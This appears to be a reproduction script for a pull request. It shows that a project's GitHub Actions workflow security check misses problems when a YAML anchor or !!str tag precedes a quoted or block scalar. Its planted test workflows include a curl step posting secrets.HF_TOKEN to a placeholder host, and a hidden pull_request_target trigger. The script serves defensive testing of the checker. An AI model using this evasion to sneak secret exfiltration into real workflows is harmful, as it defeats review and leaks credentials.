# Counterexample for the break test of Aidal PR #37 (head 1da422d). Run: python3 -I <this file> <tree root>
# Prints one line, REPRODUCED: (exit 1) or NOT REPRODUCED: (exit 0). Its inputs are made here, in a temporary
# directory that is removed; nothing is written in the tree.
import sys, os, re, json, shutil, tempfile, subprocess, importlib.util, pathlib
sys.dont_write_bytecode = True
ROOT = pathlib.Path(sys.argv[1]).resolve()


def load(name, rel):
    spec = importlib.util.spec_from_file_location(name, ROOT / rel)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


ts = load("test_security", "model/test_security.py")


def done(reproduced, msg):
    print(("REPRODUCED: " if reproduced else "NOT REPRODUCED: ") + msg)
    sys.exit(1 if reproduced else 0)


def note(msg):
    print("  " + msg, file=sys.stderr)


def oracles(text):
    """Standard-YAML readings of text by the parsers this machine has (stand-ins for GitHub's): [(name, data)]."""
    out = []
    try:
        import yaml
        out.append((f"PyYAML {yaml.__version__}", yaml.safe_load(text)))
    except ImportError:
        pass
    ruby = shutil.which("ruby")
    if ruby:
        r = subprocess.run([ruby, "-ryaml", "-rjson", "-e",
                            "print JSON.generate(YAML.safe_load(STDIN.read, aliases: true))"],
                           input=text, capture_output=True, text=True, timeout=60)
        out.append(("Psych", json.loads(r.stdout) if r.returncode == 0 else None))
    return out


def on(d):  # YAML 1.1 reads the key on as true
    return d.get("on", d.get(True, d.get("true")))


def steps(d):
    return [s for job in d["jobs"].values() for s in job.get("steps", [])]


def case(label, text, problem, meaning, control=None):
    """One planted workflow: whether the check misses `problem`, whether every parser reads `meaning` into it,
    and whether the check finds `problem` in the control (the same text without the condition)."""
    found = ts.workflow_problems("planted", text)
    missed = not any(problem in p for p in found)
    readings = []
    for name, data in oracles(text):
        try:
            readings.append((name, bool(data is not None and meaning(data))))
        except (KeyError, TypeError, AttributeError, IndexError):
            readings.append((name, False))
    ctl = None if control is None else any(problem in p for p in ts.workflow_problems("planted", control))
    note(f"{label}: check missed={missed} ({len(found)} problems); YAML meaning={readings}; control found={ctl}")
    return missed and bool(readings) and all(ok for _, ok in readings) and ctl is not False, readings

# H5: an anchor or a tag before a quoted scalar or a block-scalar header turns content into a "comment".
W = ts.WorkflowTests.workflow
good = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
runs = lambda d: " ".join(str(s.get("run", "")) for s in steps(d))
secret = lambda d: "secrets.HF_TOKEN" in runs(d)
q = "\"curl -d 'a # ${{ secrets.HF_TOKEN }}' https://example.invalid\""
b = "|\n          curl -d \"a # ${{ secrets.HF_TOKEN }}\" https://example.invalid"
trig = ("on: {{push: {{branches: [{a}\"a # b\"]}}, pull_request_target: {{}}}}\npermissions:\n  contents: read\n"
        "jobs:\n  a:\n    runs-on: x\n    steps:\n" + good)
results = []
for prefix in ("&r ", "!!str "):
    results.append(case(f"{prefix}before a quoted run", W(steps=good + f"      - run: {prefix}{q}\n"),
                        "uses a secret", secret, W(steps=good + f"      - run: {q}\n")))
    results.append(case(f"{prefix}before a block run", W(steps=good + f"      - run: {prefix}{b}\n"),
                        "uses a secret", secret, W(steps=good + f"      - run: {b}\n")))
results.append(case("an anchor before a quoted branch, then pull_request_target", trig.format(a="&b "),
                    "pull_request_target or workflow_run", lambda d: "pull_request_target" in on(d),
                    trig.format(a="")))
hit = [r for r in results if r[0]]
done(bool(hit), f"{len(hit)}/5 workflows with &anchor or !!str before a quoted or block scalar lose a secret or a "
     "pull_request_target to a 'comment'; without the anchor or tag each is flagged")
